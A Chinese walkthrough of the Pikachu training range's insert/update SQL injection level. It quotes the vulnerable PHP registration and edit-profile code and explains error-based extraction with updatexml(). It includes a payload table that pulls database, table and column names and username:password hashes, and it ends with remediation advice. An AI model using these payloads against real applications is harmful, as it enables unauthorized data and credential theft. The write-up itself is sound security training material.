# "insert/update" 注入 —— 写操作没有回显位，改走报错注入

- **原理**：本关的注入点在 `insert into member(...) values(...)` 与 `update member set ... where ...` 两处拼接上。两者都是**写操作**，执行完只返回「注册成功 / 修改成功」，不把查询结果行交给页面，所以没有回显位；但 `execute()` 函数遇到 SQL 错误会 `exit(mysqli_error($link))`，把 MySQL 报错原文直接打印出来 —— 数据就是从这条报错里出去的。
- **条件**：字段值直接拼进 SQL、未做 `escape()` 转义（注册页注释掉了转义）、数据库报错原文对页面可见；本关参数在 POST 请求体（注册/改资料）。
- **适用场景**：`insert ... values('$x')`、`update ... set a='$x' where ...` 这类写语句，或任何「有报错、无回显」的注入点。考点在**认清写操作下 `order by` / `union` 会失效，及时切换到报错注入**。

## 题目信息

| 项目 | 内容 |
| --- | --- |
| 分类 | Pikachu → SQL-Inject → "insert/update" 注入 |
| 页面 | 注册 `/pikachu-master/vul/sqli/sqli_reg.php`；登录 `sqli_login.php`；改资料 `sqli_edit.php` |
| 工具 | 浏览器表单 / Burp Suite Repeater |
| 目标 | 找到真正的注入点 → 确认报错通道 → 用 `updatexml()` 把库名、表名、字段名、数据带出来 |

## 页面功能

本关不再是单个查询框，而是一套「注册 → 登录 → 改资料」的会员流程，注入点藏在写库语句里。以下源码均为本地靶场实际读取确认。

**1. 登录页 `sqli_login.php`（第 29–43 行）—— 不是注入点**

```php
if(isset($_GET['submit'])){
    if($_GET['username']!=null && $_GET['password']!=null){
        //转义，防注入
        $username=escape($link, $_GET['username']);
        $password=escape($link, $_GET['password']);
        $query="select * from member where username='$username' and pw=md5('$password')";
        ...
        }else{
            $html.="<p>登录失败,请重新登录</p>";
        }
```

两个关键事实：登录参数走 GET 且做了 `escape()` 转义，注不进去；登录失败只输出固定文案「登录失败,请重新登录」，不显示 SQL 报错 —— 在这里怎么测都「没变化」。

**2. 注册页 `sqli_reg.php`（第 25–42 行）—— INSERT 注入点**

```php
if(isset($_POST['submit'])){
    if($_POST['username']!=null && $_POST['password']!=null){
//      $getdata=escape($link, $_POST);//转义

        //没转义,导致注入漏洞,操作类型为insert
        $getdata=$_POST;
        $query="insert into member(username,pw,sex,phonenum,email,address)
                values('{$getdata['username']}',md5('{$getdata['password']}'),
                       '{$getdata['sex']}','{$getdata['phonenum']}',
                       '{$getdata['email']}','{$getdata['add']}')";
        $result=execute($link, $query);
        if(mysqli_affected_rows($link)==1){
            $html.="<p>注册成功,请返回<a href='sqli_login.php'>登录</a></p>";
        }else{
            $html.="<p>注册失败,请检查下数据库是否还活着</p>";
        }
```

表单六个字段：username（用户）、password（密码）、sex（性别）、phonenum（手机）、email（地址）、add（住址）。全部未转义，只有前两个必填。

**3. `execute()`（`inc/mysql.inc.php`）—— 报错通道为什么是开的**

```php
function execute($link,$query){
    $result=mysqli_query($link,$query);
    if(mysqli_errno($link)){
        exit(mysqli_error($link));   // 有错直接打印 MySQL 报错原文并退出
    }
    return $result;
}
```

只要 SQL 出错，页面就把 MySQL 报错原文打印出来。这就是本关能用报错注入的根本原因。

**4. 改资料页 `sqli_edit.php`（第 31–44 行）—— UPDATE 注入点（需登录）**

```php
$query="update member set sex='{$getdata['sex']}',phonenum='{$getdata['phonenum']}',
        address='{$getdata['add']}',email='{$getdata['email']}'
        where username='{$_SESSION['sqli']['username']}'";
```

同样是未转义拼接，登录后进会员中心改资料，这一处也能注入。

## 前置知识点

**1. 写操作与读操作的根本差别**

| 对比项 | 前四关 SELECT 注入 | 本关 INSERT / UPDATE 注入 |
| --- | --- | --- |
| 语句类型 | 读数据 | 写数据 |
| 回显通道 | 查询结果的行 | 数据库的报错文本 |
| 摸列数 / `union` | 可用 | **不可用** |
| 取数据手法 | `union select` | 报错注入 `updatexml()` |
| 收尾方式 | 注释法 `' ... -- ` | **配平法**（注释会剪断 `values(...)` 的括号） |

一句话：`union` 是把结果行冒充成正常数据塞进回显位；写操作没有「结果行」这个概念，这条路从语句类型上就不成立。

**2. 报错注入原理：为什么 `updatexml()` 能带出数据**

`updatexml()` 是 MySQL 内置的 XML 处理函数，本职是「按 XPath 路径修改 XML 节点」：

```sql
updatexml(XML文档, XPath路径, 新值)
```

第 2 个参数必须是合法 XPath（如 `/a/b`）。塞进非法值，MySQL 不会安静返回 NULL，而是抛错并把那个非法值原样印出来：

```text
XPATH syntax error: '~pikachu'
```

关键一步：不让这个值写死，而是让查询结果先算出来再拼进去：

```text
concat(0x7e, (select database()))
   ↑          ↑
   ~      +   pikachu        →   "~pikachu"
```

`concat()` 只负责字符串拼接，**不是「传送数据」**；`0x7e` 是 `~` 的十六进制，不用引号，既能避免与外层闭合引号冲突，又保证 XPath 一定非法、并作为数据起始标记。真正把数据带出来的通道是 **MySQL 的报错文本 + 页面把报错打印出来**。

**快递比喻**：`updatexml` 是个只收规范地址的窗口，你故意把想偷看的内容写在地址栏；窗口拒收，并在退单上原样印出「地址无效：~仓库第3排密码」—— 你没拆包裹，是从拒收理由里读到的。

同类可用函数：`extractvalue()`、`floor()+rand()+group by`、`exp()`，原理都是「制造报错 + 把结果塞进报错文本」。

## 与之相关的区别

同一套 SQL-Inject 分组里，前面四关的收尾手法放到本关会直接失败，原因只有一条：本关是写语句。

| 关卡 | 语句 | 能不能 `union` | 收尾 |
| --- | --- | --- | --- |
| 数字型（POST） | `select ... where id=$id` | 能 | 无需闭合 |
| 字符型（GET） | `select ... where name='$name'` | 能 | `' ... -- ` |
| 搜索型（GET） | `select ... where username like '%$name%'` | 能 | `%' ... -- ` |
| XX型（GET） | `select ... where name=('$name')` | 能 | `') ... -- ` |
| `"insert/update"`（本关） | `insert ... values('...')` / `update ... set ...` | **不能** | 配平法 `0' ... or '` |

## 测试流程

**步骤 1：确认报错通道（英文单引号）**

进注册页，用**英文输入法**在「用户」填一个 `'`，密码随意，其他留空，点 submit。

后端拼出：

```sql
insert into member(...) values(''',md5('123'),'','','','')
```

页面吐出：

```text
You have an error in your SQL syntax; check the manual ... near ''','','','')' at line 1
```

→ 报错通道确认，且证明输入确实被拼进 SQL 未转义。更稳的做法：用 Burp Suite Repeater 改请求体，把 `username=` 写成 `%27`（英文单引号的 URL 编码）。

**步骤 2：选注入位置与收尾方式**

推荐放在最后一个字段「住址」（`add`），因为它后面只剩 `')`，闭合最干净。

必须用**配平法**，不能用 `-- ` 注释：

```sql
values('...', ..., '{$add}')
                    ↑ 末尾是 ')
```

如果用 `-- ` 注释，会把 `)` 一起剪掉，整条 SQL 语法坏掉。所以补一个 `'` 把原引号「接回来」，让 insert 语法完整：

```sql
住址填：0' or updatexml(1,concat(0x7e,(select database())),1) or '
拼成：'0' or updatexml(1,concat(0x7e,(select database())),1) or '')
```

**步骤 3：拿库名**

住址字段填：

```text
0' or updatexml(1,concat(0x7e,(select database())),1) or '
```

返回 `XPATH syntax error: '~pikachu'` → 库名 `pikachu`。

**步骤 4：库 → 表 → 字段 → 数据**

全部沿用 `0' or updatexml(1,concat(0x7e,(子查询)),1) or '` 这个外壳，只换中间的子查询，且语句内部不出现单引号：

- 查表名：`0' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())),1) or '`
- 查「表名:字段名」一次捞全：`0' or updatexml(1,concat(0x7e,(select group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database())),1) or '`
- 取数据：`0' or updatexml(1,concat(0x7e,(select group_concat(用户名字段,0x3a,密码字段) from 目标表名)),1) or '`

`0x3a` 是冒号 `:` 的十六进制，不用引号，避免与外层闭合引号冲突。

**长度限制**：`updatexml` 一次最多带出 32 个字符，串太长会被截断。不够用时套 `substr(...,1,31)` / `substr(...,32,31)` 分段取，或加 `limit 0,1`、`limit 1,1` 一条条拿。密码通常是 MD5（32 位），正好卡在上限，用 `substr(pw,1,16)`、`substr(pw,17,16)` 分两段最稳。

**步骤 5（补充路径）：UPDATE 注入**

正常注册一个干净账号 → 登录 → 进会员中心「修改资料」页 `sqli_edit.php`，字段里同样用配平 + `updatexml()`：

```text
0' or updatexml(1,concat(0x7e,(select database())),1) or '
```

因为 `update member set ... where username='...'` 后面还有 `where` 条件，注释法同样会把 `where` 剪掉，配平法更稳。

## Payload

| 目的 | payload（填在「住址」/ `add` 字段） | 预期现象 |
| --- | --- | --- |
| 确认报错通道 | `'`（英文单引号） | `You have an error in your SQL syntax ... near ''','','','')'` |
| 库名 | `0' or updatexml(1,concat(0x7e,(select database())),1) or '` | `XPATH syntax error: '~pikachu'` |
| 表名 | `0' or updatexml(1,concat(0x7e,(select group_concat(table_name) from information_schema.tables where table_schema=database())),1) or '` | `~member,users,...` |
| 表名+字段 | `0' or updatexml(1,concat(0x7e,(select group_concat(table_name,0x3a,column_name) from information_schema.columns where table_schema=database())),1) or '` | `~member:username,member:pw,...` |
| 取数据 | `0' or updatexml(1,concat(0x7e,(select group_concat(username,0x3a,pw) from member)),1) or '` | `~admin:...,allen:...` |
| 分段取（超 32 字符） | `0' or updatexml(1,concat(0x7e,(select substr(group_concat(username,0x3a,pw),1,31) from member)),1) or '` | 前 31 字符 |
| UPDATE 路径 | 同上外壳，填在 `sqli_edit.php` 任一字段 | 同样返回 `XPATH syntax error` |

## 操作步骤

1. 打开 `sqli_reg.php`，其他字段留空，只在「用户」填一个英文 `'`，点 submit —— 页面应回显 SQL 语法错误。
2. 把注入点定在最后一个字段「住址」，用 `0' or updatexml(...) or '` 配平外壳，先取 `database()`。
3. 换子查询依次取表名、`表名:字段名`，从输出里挑存账号密码的表与字段。
4. 取数据；若被 32 字符截断，用 `substr()` 分段或 `limit` 逐条。
5. 若想走 UPDATE 路径：注册干净账号 → 登录 → 进 `sqli_edit.php`，用同一外壳注入。

## 踩坑记录

1. **认准注入点**：登录页是 GET + `escape()` + 固定失败文案，不是入口；注入在注册（insert）和登录后改资料（update）。
2. **英文 `'` 与中文 `’` 必须分清**：中文弯引号只是普通字符，会「注册成功」造成「没反应」的假象；用 `%27` 最保险。
3. **写操作没有回显位**：`order by` / `union` 失效，改走报错注入。
4. **收尾用配平、不用注释**：注释会剪断 `values(...)` 的 `)` 或 `update ... where ...` 的 `where`。
5. **首选最后一个字段注入**：`add` 后面只剩 `')`，闭合最简单。
6. **`or` 表达式开头用数字 `0` 不用字母 `x`**：避免 `Truncated incorrect DOUBLE value`。
7. **`updatexml` 上限 32 字符**：分段 `substr()` 或 `limit` 取。
8. **语句内部禁止再出现单引号**：冒号用 `0x3a`、前缀用 `0x7e`、库名用 `database()`。

## 排错清单

| 现象 | 排查方向 |
| --- | --- |
| 填了 `'` 却显示「注册成功」 | 用了中文弯引号；切英文输入法或改用 `%27` |
| 登录页怎么输都「登录失败,请重新登录」 | 正常：登录是 GET + 转义 + 固定文案，换注入点 |
| 报 `Truncated incorrect DOUBLE value: 'x'` | `or` 左边用了字母；换成 `0'` 开头 |
| 报语法错，提示 `near '...')'` | 用了 `-- ` 注释把 `)` 剪掉了；改配平法补 `'` |
| 报错里只有 `~` 后面一小截 | `updatexml` 32 字符上限，用 `substr()` 分段 |
| 报 `XPATH syntax error` 但内容是空的 | 子查询没结果（表名/字段名写错或该表为空） |
| 注册页提示「注册失败,请检查下数据库是否还活着」 | 语句被破坏但没到报错分支；检查引号配平 |
| 改资料页注入无效 | 未登录或 session 失效，先正常登录 |

## 疑问与解决全记录

| # | 当时的疑问 / 现象 | 原因 | 解决方式 |
| --- | --- | --- | --- |
| 1 | 为什么 `updatexml` 能报错带数据？ | MySQL 报错时会把「导致报错的非法 XPath 值」原样印出来 | 让 `concat(0x7e,(子查询))` 先算出查询结果，再作为非法 XPath 交给 `updatexml` |
| 2 | `concat(0x7e,(select database()))` 是传送数据的意思吗？ | 不是，`concat` 只做字符串拼接 | 数据通道是 MySQL 报错文本 + 页面显示报错；`concat` 只把结果包装成「`~` 开头」的非法路径 |
| 3 | `updatexml` 是负责处理什么的函数？ | MySQL 内置 XML 文档处理函数，按 XPath 改节点 | 利用「XPath 非法时把输入印进报错」这个副作用；函数本身没有窃取功能 |
| 4 | 怎么判断这题要用报错注入？ | 关卡是 insert/update（写操作，`union` 出局），且 Pikachu 会显示报错原文 | 写操作 → `union` 出局 → 加 `'` 看页面给不给报错 → 给就用报错注入，不给就盲注 |
| 5 | 在登录页怎么输都只显示「登录失败,请重新登录」，不变 | 看源码：登录是 GET 且 `escape()` 转义，失败只输出固定文案，不显示报错 | 放弃登录框，转去注册页（insert 未转义） |
| 6 | 注册页前两个字段填了单引号却显示「注册成功」，没报错 | 填的是中文输入法下的弯引号 `’` / `‘`，只是普通字符，不破坏 SQL 语法 | 切英文输入法输笔直的 `'`，或直接在 Repeater 请求体里写 `%27`；实测英文 `'` 立刻报 SQL 语法错 |
| 7 | 用户强调「我注册了你别把我当傻子」 | 前面误以为他没注册、反复让他点注册链接，实际是注册后登录不上 | 承认误判，改从「注册时带 `'` / 弯引号导致数据对不上」切入，并说明做题根本不需要先登录成功 |
| 8 | 住址填 `x' or updatexml(...) or '` 报 `Truncated incorrect DOUBLE value: 'x'` | 字母 `x` 参与 `or` 运算时 MySQL 试图转为数字，严格模式下先报截断错误，把 `updatexml` 挡在前面 | 开头字母换成数字：`0' or updatexml(...) or '`，本地实测直接返回 `XPATH syntax error: '~pikachu'` |
| 9 | 为什么不用 `-- ` 注释？ | `values(...,'{$add}')` 末尾有 `)`，`-- ` 会把 `)` 一起注释掉，整条 insert 语法错 | 用配平法补 `'` 接回原引号，让 insert 语句结构完整 |

## 原理总结

1. **语句类型决定取数手法**：SELECT 有结果行 → `union`；INSERT / UPDATE 没有结果行 → 只能靠报错。
2. **报错注入的三件套**：一个必然出错的函数（`updatexml`）、一个把结果拼进非法参数的外壳（`concat(0x7e, ...)`）、一个把报错原文打印到页面的入口（`execute()` 里的 `exit(mysqli_error())`）。
3. **写语句的收尾只能配平**：`values(...)` 和 `where ...` 后面的括号/条件一旦被注释掉，整条语句就废了，所以用 `or '` 把原引号接回来。
4. **注入字段选末尾**：越靠后的字段，后面残留的结构越少，闭合越省事。
5. **引号字符集是隐藏陷阱**：中文弯引号不参与 SQL 语法，会让你误判「没有注入」。

## 修复方案

1. **参数化查询（首选）**：PDO 预处理或 `mysqli_stmt_bind_param`，把六个字段全部绑定为值，insert/update 都不能被拼接破坏。
2. **恢复 `escape()` 转义**：注册页那段被注释掉的 `escape($link, $_POST)` 就是作者故意留下的漏洞，恢复即可（过渡手段）。
3. **关闭报错回显**：`execute()` 里不要把 `mysqli_error()` 直接 `exit` 到页面，改为记录日志；报错不可见则报错注入失效。
4. **字段白名单校验**：性别限定枚举，手机号 `^1\d{10}$`，邮箱格式校验，长度限制，从源头减少可注入字符。
5. **数据库最小权限**：会员库账号只需对本表增改权限，`information_schema` 的读取权限也应收紧。

- **Flag**：`________`
